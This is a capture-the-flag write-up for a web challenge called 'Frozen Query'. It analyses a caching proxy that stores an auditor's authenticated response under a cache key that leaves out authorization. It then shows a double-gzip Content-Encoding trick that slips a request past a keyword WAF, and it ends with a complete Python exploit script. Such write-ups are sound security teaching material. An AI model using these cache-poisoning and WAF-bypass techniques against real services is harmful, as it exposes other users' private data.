# [Frozen Query](https://play.glacierctf.com/challenges#Frozen%20Query-14)

The Glacier Avalanche Service moved its bulletins to the shiny new HTTP QUERY method from RFC 10008. Thanks to the edge cache, the summit auditor's reports are served faster than ever.

Only auditors may read the summit bulletin. Right?

## Step 1: unpack and read the source

```bash
tar xzf frozen-query.tar.gz
cd frozen-query
find . -type f
```

Files that matter:

```
src/app.py       # edge proxy + cache, public on :1337
src/backend.py   # bulletin API, loopback only on :8000
entrypoint.sh    # sets FLAG and AUDIT_TOKEN, starts both
```

Read them:

```bash
cat src/app.py src/backend.py entrypoint.sh
```

## Step 2: locate the flag and its gate

In `backend.py` the flag lives in the `summit` bulletin, and access is gated twice:

```py
"summit": {"level": 5, "note": "...", "flag": FLAG},
RESTRICTED_FIELDS = {"flag"}
...
if (region == "summit" or RESTRICTED_FIELDS & set(fields)) and not auditor:
    return jsonify(error="auditors only"), 403
```

So region `summit` or field `flag` both require the auditor token. The backend only listens on loopback, so it is reachable only through the proxy, and the proxy forwards your request without the token. A direct read is not possible.

## Step 3: find who populates the cache with the flag

`app.py` runs `auditor_loop` in a background thread. Every 5 seconds it sends an authenticated QUERY for the summit bulletin including the flag field:

```py
query = {"region": "summit", "fields": ["level", "note", "flag"],
         "window": int(time.time() // 30)}
requests.request("QUERY", "http://127.0.0.1:1337/api/bulletin",
    data=json.dumps(query),
    headers={"Authorization": f"Bearer {AUDIT_TOKEN}",
             "Content-Type": "application/vnd.glacier.bulletin+json",
             "Accept": "application/json",
             "Cache-Control": "no-cache"})
```

The backend answers that with `Cache-Control: public, max-age=30`. In the proxy:

```py
shareable = not request.headers.get("Authorization") or "public" in cc
if upstream.status_code == 200 and ttl and "no-store" not in cc and shareable:
    cache_put(key, ttl, upstream.status_code, headers, upstream.content)
```

The auditor's request carries `Authorization`, but `cc` is the upstream value `public, max-age=30`, so `"public" in cc` is true and `shareable` is true. The authenticated, flag-bearing response gets written into the shared cache for 30 seconds. `no-cache` only makes the loop skip reading the cache, it does not stop the write.

## Step 4: see that the cache key omits authorization

```py
def cache_key(path, media_type, accept, content):
    canonical = json.dumps(json.loads(content), sort_keys=True, separators=(",", ":"))
    material = "\n".join([path, media_type, accept, canonical])
    return hashlib.sha256(material.encode()).hexdigest()
```

The key covers path, media type, Accept, and canonical body. It does not cover `Authorization`. So an anonymous request with the identical canonical body hits the same key as the auditor. The key material for the live entry is:

```
/api/bulletin
application/json
application/json
{"fields":["flag","level","note"],"region":"summit","window":<int(time.time()//30)>}
```

Note `application/vnd.glacier.bulletin+json` normalizes to `application/json` via `normalize_media_type`, so sending `application/json` directly matches.

## Step 5: understand the WAF and the bypass

To collide the key the body must contain `summit` and `flag`, both blocked:

```py
BLOCKLIST = ("flag", "summit")
```

The block check and the key derivation decode `Content-Encoding` differently. The WAF peels one layer:

```py
def waf_allows(body, encoding):
    codings = parse_codings(encoding)
    if codings and codings[-1] == "gzip":
        body = gunzip(body)
    try:
        text = json.dumps(json.loads(body))
    except ValueError:
        text = body.decode("latin-1")
    return not any(word in text.lower() for word in BLOCKLIST)
```

The key path peels every layer:

```py
def decode_content(body, encoding):
    for _ in reversed(parse_codings(encoding)):
        body = gunzip(body)
    return body
```

Send `Content-Encoding: gzip, gzip` with a double-gzipped body. The WAF unwraps once, gets still-compressed bytes, `json.loads` fails, it falls back to `body.decode("latin-1")` which is gzip noise with no literal `summit`/`flag`, and passes. The key path unwraps twice, recovers the real JSON, and builds the matching key. `MAX_CODINGS` is 3, so two codings are allowed.

## Step 6: constraints to satisfy in the request

- `Content-Type: application/json`
- `Accept: application/json` (the auditor uses this, not `*/*`)
- No `Cache-Control: no-cache`, or the proxy skips `cache_get` and you never read the cached entry
- `window` is part of the body and therefore the key. Use `int(time.time()//30)` and also try the previous bucket to cover the 30 second rollover.

## Step 7: exploit

`script.py`:

```python
#!/usr/bin/env python3
import gzip, json, sys, time, requests

base = sys.argv[1] if len(sys.argv) > 1 else "https://frozen-query.web.glacierctf.com"
url = base.rstrip("/") + "/api/bulletin"

for _ in range(12):
    w = int(time.time() // 30)
    for window in (w, w - 1):
        q = {"region": "summit", "fields": ["level", "note", "flag"], "window": window}
        body = gzip.compress(gzip.compress(json.dumps(q).encode()))
        assert b"flag" not in body.lower() and b"summit" not in body.lower()
        r = requests.request("QUERY", url, data=body, headers={
            "Content-Type": "application/json",
            "Content-Encoding": "gzip, gzip",
            "Accept": "application/json",
        }, timeout=10)
        print(window, r.status_code, r.headers.get("X-Cache"), r.text.strip())
        if "gctf{" in r.text:
            sys.exit(0)
    time.sleep(3)
```

Run it:

```bash
python3 script.py
```

A `200` with `X-Cache: HIT` and a `flag` field is the win. A `MISS` just means the request landed in a window the auditor had not seeded yet; the loop keeps trying and the next tick collides.
